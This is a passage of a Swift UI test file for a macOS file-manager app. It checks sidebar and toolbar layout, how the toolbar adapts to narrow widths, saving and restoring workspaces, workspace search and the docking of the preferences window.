        let data = try JSONEncoder().encode(custom)
        let roundTripped = try JSONDecoder().decode(UserSettings.self, from: data)
        #expect(roundTripped.fileColoringEnabled == true)
        #expect(roundTripped.customEditorApp == "/System/Applications/TextEdit.app")
        #expect(roundTripped.quickLaunchItems.count == 1)
    }

    // MARK: - 14. Sidebar & Toolbar Geometry, Disclosure Chevrons & Trailing Symbol Pill

    @MainActor
    @Test("Sidebar removes top toggle/search buttons, hides left outline cell, and places disclosure chevron on the right")
    func sidebarHeaderAndRightAlignedChevronLayout() {
        let sidebar = SidebarView(frame: NSRect(x: 0, y: 0, width: 224, height: 480))
        let topIconButtons = sidebar.subviews.compactMap { $0 as? IconToolButton }
        #expect(!topIconButtons.contains(where: { $0.symbolName == "sidebar.left" || $0.symbolName == "magnifyingglass" }))

        let child = SidebarNode(id: "loc-1", kind: .location, title: "Tmp", iconName: "folder", path: "/tmp")
        let nonEmptySection = SidebarNode(id: "sec-test", kind: .section, title: "Test", children: [child])
        let emptySection = SidebarNode(id: "sec-ws", kind: .section, title: "Workspaces", children: [])
        sidebar.setNodes([nonEmptySection, emptySection])
        sidebar.layoutSubtreeIfNeeded()

        let scroll = sidebar.subviews.compactMap { $0 as? NSScrollView }.first
        let outline = scroll?.documentView as? NSOutlineView
        #expect(outline != nil)
        guard let outline else { return }

        #expect(outline.frameOfOutlineCell(atRow: 0) == .zero)

        let row0 = outline.row(forItem: nonEmptySection)
        #expect(row0 == 0)
        let cell0 = outline.view(atColumn: 0, row: row0, makeIfNecessary: true) as? SidebarCellView
        #expect(cell0 != nil)
        cell0?.layoutSubtreeIfNeeded()
        if let cell0 {
            let titleField = cell0.subviews.compactMap { $0 as? NSTextField }.first { $0.stringValue == "Test" }
            let chevronImg = cell0.subviews.compactMap { $0 as? NSImageView }.first { !$0.isHidden }
            #expect(titleField != nil)
            #expect(chevronImg != nil)
            if let titleField, let chevronImg {
                #expect(chevronImg.frame.minX > titleField.frame.maxX)
                #expect(chevronImg.frame.maxX <= cell0.bounds.width - DesignTokens.sidebarPillInset)
            }
        }

        let emptyRow = outline.row(forItem: emptySection)
        #expect(emptyRow >= 0)
        let emptyCell = outline.view(atColumn: 0, row: emptyRow, makeIfNecessary: true) as? SidebarCellView
        #expect(emptyCell != nil)
        if let emptyCell {
            let visibleChevron = emptyCell.subviews.compactMap { $0 as? NSImageView }.first { !$0.isHidden }
            #expect(visibleChevron == nil)
        }
    }

    @MainActor
    @Test("Toolbar removes sidebar toggle button and search box while right-aligning preview beside terminal")
    func toolbarButtonOrderAndNoSidebarToggle() {
        let toolbar = ToolbarView(frame: NSRect(x: 0, y: 0, width: 1000, height: 44))
        toolbar.setSidebarVisible(false)
        toolbar.layoutSubtreeIfNeeded()

        let buttons = toolbar.subviews.compactMap { $0 as? IconToolButton }
        #expect(!buttons.contains(where: { $0.symbolName == "sidebar.left" }))
        #expect(!toolbar.subviews.contains(where: { $0 is NSTextField }))

        let terminalBtn = buttons.first { $0.symbolName == "terminal" }
        let previewBtn = buttons.first { $0.symbolName == "sidebar.right" }
        #expect(terminalBtn != nil)
        #expect(previewBtn != nil)
        if let previewBtn, let terminalBtn {
            #expect(previewBtn.frame.minX > terminalBtn.frame.maxX)
        }
    }

    @MainActor
    @Test("MainWindowController uses unifiedCompact toolbar and aligns traffic lights with toolbar controls")
    func mainWindowUnifiedCompactTrafficLightAlignment() throws {
        let originalShowSidebar = AppState.shared.settings.showSidebar
        defer { AppState.shared.updateSettings { $0.showSidebar = originalShowSidebar } }

        let controller = MainWindowController()
        let window = try #require(controller.window)
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()
        controller.toolbarView.layoutSubtreeIfNeeded()

        #expect(window.toolbar != nil)
        #expect(window.toolbarStyle == .unifiedCompact)
        #expect(window.titlebarSeparatorStyle == .none)
        #expect(controller.sidebarView.headerHeight == controller.toolbarView.frame.height)

        let closeBtn = try #require(window.standardWindowButton(.closeButton))
        let miniBtn = try #require(window.standardWindowButton(.miniaturizeButton))
        let zoomBtn = try #require(window.standardWindowButton(.zoomButton))

        let toolbarButtons = controller.toolbarView.subviews.compactMap { $0 as? IconToolButton }
        let previewBtn = try #require(toolbarButtons.first { $0.symbolName == "sidebar.right" })
        let previewMidYInWin = controller.toolbarView.convert(previewBtn.frame, to: nil).midY

        for trafficBtn in [closeBtn, miniBtn, zoomBtn] {
            let trafficMidYInWin = trafficBtn.convert(trafficBtn.bounds, to: nil).midY
            #expect(abs(trafficMidYInWin - previewMidYInWin) <= 1.0)
        }

        // 隐藏侧栏时，导航按钮组应严格避让交通灯
        if AppState.shared.settings.showSidebar {
            controller.toggleSidebar()
        }
        controller.layoutWindowSubtree()
        controller.toolbarView.layoutSubtreeIfNeeded()

        let backBtn = try #require(toolbarButtons.first { $0.symbolName == "chevron.left" })
        let backInWin = controller.toolbarView.convert(backBtn.frame, to: nil)
        let zoomInWin = zoomBtn.convert(zoomBtn.bounds, to: nil)
        #expect(backInWin.minX >= zoomInWin.maxX + 10)
    }

    @MainActor
    @Test("ToolbarView lays out grouped controls in strict non-overlapping left-to-right order at 1000pt")
    func toolbarGroupedOrderAndNoOverlapAtStandardWidth() throws {
        let pane = PaneState(currentURL: FileManager.default.homeDirectoryForCurrentUser, viewMode: .list)
        let tab = WindowTab(layout: .single, panes: [pane])
        let toolbar = ToolbarView(frame: NSRect(x: 0, y: 0, width: 1000, height: DesignTokens.titleToolbarHeight))
        toolbar.sync(pane: pane, tab: tab, sidebarVisible: true, previewVisible: true, stashVisible: false, stashCount: 0)
        toolbar.layoutSubtreeIfNeeded()

        let buttons = toolbar.subviews.compactMap { $0 as? IconToolButton }
        let backBtn = try #require(buttons.first { $0.symbolName == "chevron.left" })
        let forwardBtn = try #require(buttons.first { $0.symbolName == "chevron.right" })
        let upBtn = try #require(buttons.first { $0.symbolName == "arrow.up" })
        let viewModeSeg = try #require(toolbar.subviews.compactMap { $0 as? GotooSegmentedPill }.first)
        let viewPrefix = String(format: GotooL10n.text("toolbar.viewFormat", defaultValue: "View: %@"), "")
        let viewCompactBtn = try #require(buttons.first { $0.toolTip?.hasPrefix(viewPrefix) == true })
        let sortBtn = try #require(buttons.first { $0.symbolName == "arrow.up.arrow.down" })
        let layoutLabel = GotooL10n.text("toolbar.layout", defaultValue: "Pane Layout")
        let layoutBtn = try #require(buttons.first { $0.toolTip?.contains(layoutLabel) == true })
        let syncBtn = try #require(buttons.first { $0.symbolName == "arrow.left.arrow.right" })
        let stashBtn = try #require(buttons.first { $0.symbolName == "tray.and.arrow.down" })
        let appearanceBtn = try #require(buttons.first { $0.symbolName == "moon" || $0.symbolName == "sun.max" })
        let overflowBtn = try #require(buttons.first { $0.symbolName == "ellipsis" })
        let terminalBtn = try #require(buttons.first { $0.symbolName == "terminal" })
        let previewBtn = try #require(buttons.first { $0.symbolName == "sidebar.right" })

        #expect(viewModeSeg.isHidden == false)
        #expect(viewCompactBtn.isHidden == true)
        #expect(overflowBtn.isHidden == true)
        #expect(syncBtn.isHidden == true)

        #expect(!toolbar.subviews.contains(where: { $0 is PathBarView }))
        #expect(!toolbar.subviews.contains(where: { $0 is NSTextField }))

        let orderedViews: [NSView] = [
            backBtn, forwardBtn, upBtn,
            viewModeSeg, sortBtn, layoutBtn, stashBtn, appearanceBtn,
            terminalBtn, previewBtn,
        ]
        for pair in zip(orderedViews, orderedViews.dropFirst()) {
            #expect(pair.0.frame.maxX <= pair.1.frame.minX)
        }
        #expect(upBtn.frame.maxX < viewModeSeg.frame.minX)
        #expect(terminalBtn.frame.minX > appearanceBtn.frame.maxX)
        #expect(previewBtn.frame.minX > terminalBtn.frame.maxX)
    }

    @MainActor
    @Test("ToolbarView degrades cleanly across Tier 2 and Tier 3 at narrow multi-pane widths")
    func toolbarThreeTierResponsiveDegradation() throws {
        let home = FileManager.default.homeDirectoryForCurrentUser
        let panes = [
            PaneState(currentURL: home, viewMode: .icons),
            PaneState(currentURL: home, viewMode: .list),
        ]
        let tab = WindowTab(layout: .vertical, panes: panes)

        func visiblePrimaryControls(in toolbar: ToolbarView) -> [NSView] {
            var views: [NSView] = []
            for sub in toolbar.subviews {
                if sub.isHidden { continue }
                if sub is IconToolButton || sub is GotooSegmentedPill {
                    views.append(sub)
                } else if let bg = sub as? BackgroundView, bg.subviews.contains(where: { $0 is NSTextField }) {
                    views.append(bg)
                }
            }
            return views.sorted { $0.frame.minX < $1.frame.minX }
        }

        // Tier 1 (expanded): 680pt multi-pane -> 顶部留白后仍保留完整分段视图按钮
        let toolbar1 = ToolbarView(frame: NSRect(x: 0, y: 0, width: 680, height: DesignTokens.titleToolbarHeight))
        toolbar1.sync(pane: panes[0], tab: tab, sidebarVisible: true, previewVisible: true, stashVisible: false, stashCount: 2)
        toolbar1.layoutSubtreeIfNeeded()
        let seg1 = try #require(toolbar1.subviews.compactMap { $0 as? GotooSegmentedPill }.first)
        #expect(seg1.isHidden == false)
        let vis1 = visiblePrimaryControls(in: toolbar1)
        for pair in zip(vis1, vis1.dropFirst()) {
            #expect(pair.0.frame.maxX <= pair.1.frame.minX)
        }

        // Tier 2: 400pt multi-pane -> 视图模式折叠为单按钮，工作区完整保留
        let toolbar2 = ToolbarView(frame: NSRect(x: 0, y: 0, width: 400, height: DesignTokens.titleToolbarHeight))
        toolbar2.sync(pane: panes[0], tab: tab, sidebarVisible: true, previewVisible: true, stashVisible: false, stashCount: 2)
        toolbar2.layoutSubtreeIfNeeded()

        let buttons2 = toolbar2.subviews.compactMap { $0 as? IconToolButton }
        let seg2 = try #require(toolbar2.subviews.compactMap { $0 as? GotooSegmentedPill }.first)
        let viewPrefix = String(format: GotooL10n.text("toolbar.viewFormat", defaultValue: "View: %@"), "")
        let compact2 = try #require(buttons2.first { $0.toolTip?.hasPrefix(viewPrefix) == true })
        let overflow2 = try #require(buttons2.first { $0.symbolName == "ellipsis" })
        let sync2 = try #require(buttons2.first { $0.symbolName == "arrow.left.arrow.right" })
        #expect(seg2.isHidden == true)
        #expect(compact2.isHidden == false)
        #expect(overflow2.isHidden == true)
        #expect(sync2.isHidden == false)

        let vis2 = visiblePrimaryControls(in: toolbar2)
        for pair in zip(vis2, vis2.dropFirst()) {
            #expect(pair.0.frame.maxX <= pair.1.frame.minX)
        }

        // Tier 3: 330pt multi-pane -> 次要工具折叠入更多按钮并同步徽章数量
        let toolbar3 = ToolbarView(frame: NSRect(x: 0, y: 0, width: 330, height: DesignTokens.titleToolbarHeight))
        toolbar3.sync(pane: panes[0], tab: tab, sidebarVisible: true, previewVisible: true, stashVisible: false, stashCount: 3)
        toolbar3.layoutSubtreeIfNeeded()

        let buttons3 = toolbar3.subviews.compactMap { $0 as? IconToolButton }
        let seg3 = try #require(toolbar3.subviews.compactMap { $0 as? GotooSegmentedPill }.first)
        let compact3 = try #require(buttons3.first { $0.toolTip?.hasPrefix(viewPrefix) == true })
        let overflow3 = try #require(buttons3.first { $0.symbolName == "ellipsis" })
        let stash3 = try #require(buttons3.first { $0.symbolName == "tray.and.arrow.down" })
        let sync3 = try #require(buttons3.first { $0.symbolName == "arrow.left.arrow.right" })
        #expect(seg3.isHidden == true)
        #expect(compact3.isHidden == false)
        #expect(overflow3.isHidden == false)
        #expect(overflow3.badgeCount == 3)
        #expect(stash3.isHidden == true)
        #expect(sync3.isHidden == true)

        let vis3 = visiblePrimaryControls(in: toolbar3)
        for pair in zip(vis3, vis3.dropFirst()) {
            #expect(pair.0.frame.maxX <= pair.1.frame.minX)
        }
    }

    @MainActor
    @Test("ToolbarView honors trafficLightsClearance when sidebar is hidden and custom leading inset in fullscreen")
    func toolbarTrafficLightsClearanceAndCustomLeadingInset() throws {
        let toolbar = ToolbarView(frame: NSRect(x: 0, y: 0, width: 1000, height: DesignTokens.titleToolbarHeight))
        toolbar.setSidebarVisible(false)
        toolbar.layoutSubtreeIfNeeded()

        let navBg = try #require(
            toolbar.subviews.compactMap { $0 as? BackgroundView }.first { bg in
                !bg.subviews.contains { $0 is NSTextField }
            })
        #expect(navBg.frame.minX == DesignTokens.trafficLightsClearance)

        toolbar.setTrafficLightsLeadingInset(DesignTokens.windowEdgeMargin)
        toolbar.layoutSubtreeIfNeeded()
        #expect(navBg.frame.minX == DesignTokens.windowEdgeMargin)
    }

    @Test("SavedWorkspace decodes legacy JSON and round-trips iconName and WorkspaceWindowLayout")
    func savedWorkspaceLegacyAndExtendedRoundTrip() throws {
        let legacyID = UUID()
        let legacyJSON = """
            {
              "id": "\(legacyID.uuidString)",
              "name": "旧版工作区",
              "tabs": [
                {
                  "layout": "垂直双栏",
                  "panePaths": ["/tmp"]
                }
              ]
            }
            """
        let legacy = try JSONDecoder().decode(SavedWorkspace.self, from: Data(legacyJSON.utf8))
        #expect(legacy.id == legacyID)
        #expect(legacy.name == "旧版工作区")
        #expect(legacy.iconName == SavedWorkspace.defaultIconName)
        #expect(legacy.windowLayout == nil)
        #expect(legacy.tabs.first?.isPinned == false)
        #expect(legacy.tabs.first?.syncBrowsing == false)
        #expect(legacy.tabs.first?.activePaneIndex == 0)

        let wl = WorkspaceWindowLayout(
            windowFrame: SavedWindowFrame(x: 120, y: 80, width: 1320, height: 820),
            showSidebar: false,
            sidebarWidth: 260,
            showPreview: true,
            previewWidth: 310,
            rightPanelMode: .terminal,
            showStash: true,
            activeTabIndex: 1
        )
        let tab = SavedWorkspaceTab(
            layout: .vertical,
            panePaths: ["/tmp", "/var"],
            customTitle: "双栏",
            viewModes: [.list, .icons],
            isPinned: true,
            syncBrowsing: true,
            activePaneIndex: 1
        )
        let ws = SavedWorkspace(
            name: "新版工作区",
            tabs: [tab],
            iconName: "hammer.fill",
            windowLayout: wl
        )
        let encoded = try JSONEncoder().encode(ws)
        let decoded = try JSONDecoder().decode(SavedWorkspace.self, from: encoded)
        #expect(decoded.name == "新版工作区")
        #expect(decoded.iconName == "hammer.fill")
        #expect(decoded.windowLayout == wl)
        #expect(decoded.tabs.first == tab)
    }

    @MainActor
    @Test("MainWindowController positions WorkspaceSwitcherButton right of traffic lights and clears toolbar when sidebar hidden")
    func workspaceSwitcherPositionAndClearance() throws {
        let origSettings = AppState.shared.settings
        defer { AppState.shared.updateSettings { $0 = origSettings } }
        AppState.shared.updateSettings {
            $0.showSidebar = true
            $0.sidebarCompactRail = false
            $0.sidebarWidth = Double(DesignTokens.sidebarDefaultWidth)
        }

        let controller = MainWindowController()
        let window = try #require(controller.window)
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()
        controller.toolbarView.layoutSubtreeIfNeeded()

        let zoomBtn = try #require(window.standardWindowButton(.zoomButton))
        let zoomInWin = zoomBtn.convert(zoomBtn.bounds, to: nil)
        let wsInWin = controller.workspaceSwitcher.convert(controller.workspaceSwitcher.bounds, to: nil)

        #expect(wsInWin.minX >= zoomInWin.maxX + 10)
        #expect(abs(wsInWin.midY - zoomInWin.midY) <= 1.0)
        #expect(controller.workspaceSwitcher.frame.maxX <= controller.sidebarView.frame.maxX)
        #expect(controller.workspaceSwitcher.intrinsicContentSize.width < 100)

        if AppState.shared.settings.showSidebar {
            controller.toggleSidebar()
        }
        controller.layoutWindowSubtree()
        controller.toolbarView.layoutSubtreeIfNeeded()

        let wsHiddenInWin = controller.workspaceSwitcher.convert(controller.workspaceSwitcher.bounds, to: nil)
        let backBtn = try #require(controller.toolbarView.subviews.compactMap { $0 as? IconToolButton }.first { $0.symbolName == "chevron.left" })
        let backInWin = controller.toolbarView.convert(backBtn.frame, to: nil)
        #expect(wsHiddenInWin.minX >= zoomInWin.maxX + 8)
        #expect(backInWin.minX >= wsHiddenInWin.maxX + 6)
    }

    @MainActor
    @Test("Workspace remembers full window layout, detects changes, and restores added/closed tabs and panels")
    func workspaceSaveModifyAndRestoreChanges() throws {
        let state = AppState.shared
        let origSettings = state.settings
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        defer {
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }

        let dir1 = try makeTempDir()
        let dir2 = try makeTempDir()
        let dir3 = try makeTempDir()
        defer {
            try? FileManager.default.removeItem(at: dir1)
            try? FileManager.default.removeItem(at: dir2)
            try? FileManager.default.removeItem(at: dir3)
        }

        state.updateSettings {
            $0.activeWorkspaceID = nil
            $0.showSidebar = true
            $0.showPreview = true
        }
        let controller = MainWindowController()
        controller.bootstrap()
        while state.tabs.count > 1, let lastID = state.tabs.last?.id {
            state.closeTab(id: lastID, force: true)
        }
        controller.setPaneLayout(.vertical)
        if let panes = state.activeTab?.panes, panes.count >= 2 {
            controller.navigatePane(panes[0].id, to: dir1)
            controller.navigatePane(panes[1].id, to: dir2)
        }

        let saved = try #require(controller.saveCurrentWorkspace(name: "研发空间", iconName: "hammer.fill"))
        #expect(saved.iconName == "hammer.fill")
        #expect(controller.workspaceSwitcher.workspaceTitle == "研发空间")
        #expect(controller.workspaceSwitcher.iconName == "hammer.fill")
        #expect(controller.currentWorkspaceChangeSummary().hasChanges == false)
        #expect(controller.workspaceSwitcher.isModified == false)

        // 1. 新增标签页 + 改动窗格布局 + 隐藏侧栏与检查器 + 展开暂存架
        let extraTab = state.addTab(url: dir3, layout: .single, activate: true)
        controller.toggleSidebar()
        controller.togglePreview()
        controller.toggleStashShelf()

        let dirtySummary = controller.currentWorkspaceChangeSummary()
        #expect(dirtySummary.hasChanges == true)
        #expect(dirtySummary.tabDelta == 1)
        #expect(dirtySummary.windowLayoutChanged == true)
        #expect(controller.workspaceSwitcher.isModified == true)

        // 2. 恢复变动：退回已保存的标签数、双栏布局、目录与面板状态
        controller.restoreWorkspaceChanges()
        #expect(state.tabs.count == 1)
        #expect(state.activeTab?.layout == .vertical)
        #expect(state.activeTab?.panes[0].currentURL.standardizedFileURL == dir1.standardizedFileURL)
        #expect(state.activeTab?.panes[1].currentURL.standardizedFileURL == dir2.standardizedFileURL)
        #expect(state.settings.showSidebar == true)
        #expect(state.settings.showPreview == true)
        #expect(controller.currentWorkspaceChangeSummary().hasChanges == false)
        #expect(controller.workspaceSwitcher.isModified == false)
        _ = extraTab

        // 3. 在多标签工作区中关闭一个标签页后也可退回
        _ = state.addTab(url: dir3, layout: .single, activate: false)
        _ = try #require(controller.updateActiveWorkspace())
        #expect(state.tabs.count == 2)
        #expect(controller.currentWorkspaceChangeSummary().hasChanges == false)

        if let secondID = state.tabs.last?.id {
            state.closeTab(id: secondID, force: true)
        }
        #expect(state.tabs.count == 1)
        #expect(controller.currentWorkspaceChangeSummary().tabDelta == -1)

        controller.restoreWorkspaceChanges()
        #expect(state.tabs.count == 2)
        #expect(controller.currentWorkspaceChangeSummary().hasChanges == false)
    }

    @MainActor
    @Test("Unnamed workspace session baseline supports reverting added tabs")
    func unnamedSessionBaselineRestoreChanges() throws {
        let state = AppState.shared
        let origSettings = state.settings
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        defer {
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        state.updateSettings { $0.activeWorkspaceID = nil }
        let controller = MainWindowController()
        controller.bootstrap()
        #expect(controller.currentWorkspaceChangeSummary().hasChanges == false)
        #expect(controller.workspaceSwitcher.isModified == false)
        let baselineCount = state.tabs.count

        _ = state.addTab(url: dir, layout: .single, activate: true)
        _ = state.addTab(url: dir, layout: .single, activate: true)
        #expect(controller.currentWorkspaceChangeSummary().tabDelta == 2)
        #expect(controller.workspaceSwitcher.isModified == true)

        controller.restoreWorkspaceChanges()
        #expect(state.tabs.count == baselineCount)
        #expect(controller.currentWorkspaceChangeSummary().hasChanges == false)
    }

    @MainActor
    @Test("AppState.searchWorkspaces and WorkspacePopoverController filter by workspace name and directory path")
    func workspaceSearchAndPopoverFiltering() throws {
        let state = AppState.shared
        let origSettings = state.settings
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        defer {
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }

        let root = try makeTempDir()
        let frontDir = root.appendingPathComponent("FrontendApp", isDirectory: true)
        let docDir = root.appendingPathComponent("ArchiveDocs", isDirectory: true)
        try FileManager.default.createDirectory(at: frontDir, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: docDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: root) }

        state.updateSettings {
            $0.workspaces = []
            $0.activeWorkspaceID = nil
        }

        if let pid = state.activePane?.id {
            state.updatePane(id: pid) { $0.currentURL = frontDir }
        } else {
            _ = state.addTab(url: frontDir, layout: .single, activate: true)
        }
        let ws1 = try #require(state.saveCurrentWorkspace(name: "前端项目", iconName: "hammer.fill"))

        if let pid = state.activePane?.id {
            state.updatePane(id: pid) { $0.currentURL = docDir }
        }
        let ws2 = try #require(state.saveCurrentWorkspace(name: "文档归档", iconName: "archivebox.fill"))

        #expect(state.searchWorkspaces(query: "前端").map(\.id) == [ws1.id])
        #expect(state.searchWorkspaces(query: "ArchiveDocs").map(\.id) == [ws2.id])

        let popover = WorkspacePopoverController()
        popover.reloadData()
        #expect(popover.visibleWorkspaceIDs == [ws1.id, ws2.id])

        popover.applySearchQuery("Archive")
        #expect(popover.visibleWorkspaceIDs == [ws2.id])

        popover.applySearchQuery("不存在的关键词")
        #expect(popover.visibleWorkspaceIDs.isEmpty)
    }

    @MainActor
    @Test("WorkspacePopoverController keeps all visible subviews strictly within symmetric bounds with zero clipping")
    func workspacePopoverSymmetricBoundsAndNoClipping() throws {
        let state = AppState.shared
        let origSettings = state.settings
        let origTabs = state.currentWorkspaceTabsSnapshot()
        let origActiveIdx = state.activeTabIndex ?? 0
        defer {
            state.updateSettings { $0 = origSettings }
            if !origTabs.isEmpty {
                state.revertToWorkspaceSnapshot(tabs: origTabs, activeTabIndex: origActiveIdx)
            }
        }

        state.updateSettings {
            $0.workspaces = []
            $0.activeWorkspaceID = nil
        }

        let popover = WorkspacePopoverController()
        popover.reloadData()
        popover.view.layoutSubtreeIfNeeded()

        let bounds = popover.view.bounds
        #expect(bounds.width == 304)
        #expect(bounds.height >= 190)

        for sub in popover.view.subviews where !sub.isHidden {
            #expect(sub.frame.minX >= 0)
            #expect(sub.frame.maxX <= bounds.width)
            #expect(sub.frame.minY >= 0)
            #expect(sub.frame.maxY <= bounds.height)
        }

        let cards = popover.view.subviews.compactMap { $0 as? BackgroundView }.filter { !$0.isHidden }
        let activeCard = try #require(cards.first)
        let leftMargin = activeCard.frame.minX
        let rightMargin = bounds.width - activeCard.frame.maxX
        #expect(abs(leftMargin - rightMargin) <= 0.5)
        #expect(leftMargin == 12)
    }

    @MainActor
    @Test("GotooPillButton supports trailing symbol positioning")
    func gotooPillButtonTrailingSymbolPosition() {
        let btn = GotooPillButton(title: "高级选项", symbol: "chevron.right", style: .ghost)
        btn.symbolPosition = .trailing
        #expect(btn.symbolPosition == .trailing)
        let size = btn.intrinsicContentSize
        btn.frame = NSRect(origin: .zero, size: size)
        btn.layoutSubtreeIfNeeded()
        #expect(size.width > 40 && size.height >= 24)
        #expect(btn.bitmapImageRepForCachingDisplay(in: btn.bounds) != nil)
    }

    @MainActor
    @Test("PreviewPanelView metadata rows fill stack width and right-align values")
    func previewPanelMetaRowsRightAligned() {
        func findFirst<T: NSView>(ofType type: T.Type, in root: NSView, matching: (T) -> Bool) -> T? {
            if let match = root as? T, matching(match) { return match }
            for sub in root.subviews {
                if let found = findFirst(ofType: type, in: sub, matching: matching) { return found }
            }
            return nil
        }

        let preview = PreviewPanelView(frame: NSRect(x: 0, y: 0, width: 320, height: 560))
        preview.disableLiveQuickLookView = true

        func verifyMetaAlignment(file: String = #filePath, line: Int = #line) {
            preview.layoutSubtreeIfNeeded()
            let metaStack = findFirst(ofType: NSStackView.self, in: preview) {
                $0.orientation == .vertical && !$0.isDescendant(of: preview.lazyPreviewBoxForTesting)
            }
            #expect(metaStack != nil)
            guard let metaStack, let metaCard = metaStack.superview else { return }

            #expect(abs(metaStack.bounds.width - (metaCard.bounds.width - 20)) <= 1.0)
            #expect(metaStack.bounds.width <= preview.bounds.width)

            let visibleRows = metaStack.arrangedSubviews.filter { !$0.isHidden }
            #expect(!visibleRows.isEmpty)
            for row in visibleRows {
                #expect(abs(row.frame.width - metaStack.bounds.width) <= 1.0)
                let valLabel = row.subviews.compactMap { $0 as? NSTextField }.first { $0.alignment == .right }
                #expect(valLabel != nil)
                if let valLabel {
                    let alignedMaxX = valLabel.alignmentRect(forFrame: valLabel.frame).maxX
                    #expect(abs(alignedMaxX - row.bounds.width) <= 1.0)
                }
            }
        }

        let now = Date()
        let folderEntry = FileEntry(
            url: URL(fileURLWithPath: "/Users/sample/Public"),
            name: "Public",
            isDirectory: true,
            modificationDate: now,
            creationDate: now,
            localizedKind: "Folder"
        )
        preview.setEntries([folderEntry])
        verifyMetaAlignment()

        let longPath = "/Users/sample/" + String(repeating: "nested/", count: 16) + "target.txt"
        let longPathEntry = FileEntry(
            url: URL(fileURLWithPath: longPath),
            name: "target.txt",
            isDirectory: false,
            fileSize: 1024,
            modificationDate: now,
            creationDate: now,
            localizedKind: "Text"
        )
        preview.setEntries([longPathEntry])
        verifyMetaAlignment()

        let accountID = UUID()
        let cloudEntry = FileEntry(
            url: CloudLocationURL.make(provider: .googleDrive, accountID: accountID, remoteID: "f-align"),
            name: "Deck.pptx",
            isDirectory: false,
            fileSize: 4096,
            modificationDate: now,
            creationDate: now,
            localizedKind: "Presentation",
            isRemote: true,
            remoteID: "f-align",
            cloudSyncState: .cloudOnly,
            sizeOnDisk: 0
        )
        preview.setEntries([cloudEntry])
        verifyMetaAlignment()

        for width in [DesignTokens.previewMinWidth, 380.0] {
            preview.frame.size.width = width
            verifyMetaAlignment()
        }
    }

    @MainActor
    @Test("Preferences window docks flush to right edge of main window with matching height")
    func preferencesWindowDocksFlushRightToMainWindow() {
        // 1. Pure geometry checks
        let dialogW: CGFloat = 780

        let wideScreen = NSRect(x: 0, y: 0, width: 2560, height: 1440)
        let mainWide = NSRect(x: 100, y: 200, width: 1240, height: 780)
        let dockedWide = MainWindowController.preferencesDockedFrame(
            mainFrame: mainWide,
            dialogWidth: dialogW,
            visibleScreenFrame: wideScreen
        )
        #expect(dockedWide.minX == mainWide.maxX)
        #expect(dockedWide.minY == mainWide.minY)
        #expect(dockedWide.maxY == mainWide.maxY)
        #expect(dockedWide.height == mainWide.height)
        #expect(dockedWide.width == dialogW)

        let tightScreen = NSRect(x: 0, y: 25, width: 1512, height: 920)
        let mainTight = NSRect(x: 100, y: 100, width: 1240, height: 780)
        let dockedTight = MainWindowController.preferencesDockedFrame(
            mainFrame: mainTight,
            dialogWidth: dialogW,
            visibleScreenFrame: tightScreen
        )
        #expect(dockedTight.maxX == tightScreen.maxX)
        #expect(dockedTight.minY == mainTight.minY)
        #expect(dockedTight.height == mainTight.height)

        let secondScreen = NSRect(x: 1920, y: 0, width: 1440, height: 900)
        let mainSecond = NSRect(x: 2000, y: 50, width: 1200, height: 700)
        let dockedSecond = MainWindowController.preferencesDockedFrame(
            mainFrame: mainSecond,
            dialogWidth: dialogW,
            visibleScreenFrame: secondScreen
        )
        #expect(dockedSecond.minX == secondScreen.maxX - dialogW)
        #expect(dockedSecond.minY == mainSecond.minY)
        #expect(dockedSecond.height == mainSecond.height)

        let narrowScreen = NSRect(x: 0, y: 0, width: 600, height: 800)
        let dockedNarrow = MainWindowController.preferencesDockedFrame(
            mainFrame: NSRect(x: 50, y: 40, width: 500, height: 700),
            dialogWidth: dialogW,
            visibleScreenFrame: narrowScreen
        )
        #expect(dockedNarrow.minX == narrowScreen.minX)

        let dockedNilScreen = MainWindowController.preferencesDockedFrame(
            mainFrame: mainWide,
            dialogWidth: dialogW,
            visibleScreenFrame: nil
        )
        #expect(dockedNilScreen.minX == mainWide.maxX)
        #expect(dockedNilScreen.height == mainWide.height)

        // 2. Integration check with MainWindowController
        let controller = MainWindowController()
        guard let mainWin = controller.window else {
            Issue.record("MainWindowController window should exist")
            return
        }
        defer {
            controller.currentPreferencesWindow?.close()
            mainWin.close()
        }

        controller.showPreferences()
        guard let prefsWin = controller.currentPreferencesWindow?.window else {
            Issue.record("Preferences window should exist after showPreferences()")
            return
        }

        let expected1 = MainWindowController.preferencesDockedFrame(
            mainFrame: mainWin.frame,
            dialogWidth: prefsWin.frame.width,
            visibleScreenFrame: (mainWin.screen ?? NSScreen.main)?.visibleFrame
        )
        #expect(abs(prefsWin.frame.minX - expected1.minX) <= 1.0)
        #expect(abs(prefsWin.frame.minY - mainWin.frame.minY) <= 1.0)
        #expect(abs(prefsWin.frame.height - mainWin.frame.height) <= 1.0)

        controller.currentPreferencesWindow?.close()
        mainWin.setFrame(NSRect(x: mainWin.frame.minX, y: mainWin.frame.minY, width: mainWin.frame.width, height: 660), display: false)
        controller.showPreferences()

        let expected2 = MainWindowController.preferencesDockedFrame(
            mainFrame: mainWin.frame,
            dialogWidth: prefsWin.frame.width,
            visibleScreenFrame: (mainWin.screen ?? NSScreen.main)?.visibleFrame
        )
        #expect(abs(prefsWin.frame.minX - expected2.minX) <= 1.0)
        #expect(abs(prefsWin.frame.minY - mainWin.frame.minY) <= 1.0)
        #expect(abs(prefsWin.frame.height - mainWin.frame.height) <= 1.0)
    }

    @MainActor
    @Test("Cloud drive and connect server dialogs dock flush to right edge of main window with matching height")
